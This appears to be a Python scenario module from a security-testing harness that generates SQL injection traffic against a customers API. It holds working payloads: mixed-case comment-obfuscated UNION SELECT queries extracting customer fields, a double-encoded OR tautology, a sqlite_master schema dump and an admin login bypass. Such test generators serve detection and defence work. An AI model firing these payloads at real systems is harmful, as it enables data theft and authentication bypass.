import random

from scenarios.base import AttackRequest, Scenario

ATTACKER_IPS = [f"192.168.10.{i}" for i in range(50, 60)]


class ObfuscatedSQLiScenario(Scenario):
    name = "obfuscated_sqli"

    def build_request(self) -> AttackRequest:
        client_ip = random.choice(ATTACKER_IPS)
        headers = {
            "X-Forwarded-For": client_ip,
            "User-Agent": "Mozilla/5.0 (compatible; custom-audit/2.1)",
            "X-Scenario-Tag": self.name,
        }

        variant = random.choice(["comment_mix", "double_encode", "sqlite_meta", "post_login"])
        if variant == "comment_mix":
            return AttackRequest(
                method="GET",
                path="/api/v1/customers",
                params={
                    "id": "1'/**/UnIoN/**/SeLeCt/**/id,name,email,phone,ssn_masked,department,credit_card_last4,notes/**/FrOm/**/customers--"
                },
                headers=headers,
                scenario_tag=self.name,
            )
        if variant == "double_encode":
            return AttackRequest(
                method="GET",
                path="/api/v1/customers",
                params={"id": "1%2527%2520OR%2520%25271%2527%253D%25271"},
                headers=headers,
                scenario_tag=self.name,
            )
        if variant == "sqlite_meta":
            return AttackRequest(
                method="GET",
                path="/api/v1/customers",
                params={
                    "id": "1' UNION SELECT name,sql,type,tbl_name,CHAR(65),HEX(email),type,sql FROM sqlite_master--"
                },
                headers=headers,
                scenario_tag=self.name,
            )
        return AttackRequest(
            method="POST",
            path="/api/v1/auth/login",
            json_body={"username": "admin'/**/OR/**/1=1--", "password": "secret"},
            headers=headers,
            scenario_tag=self.name,
        )
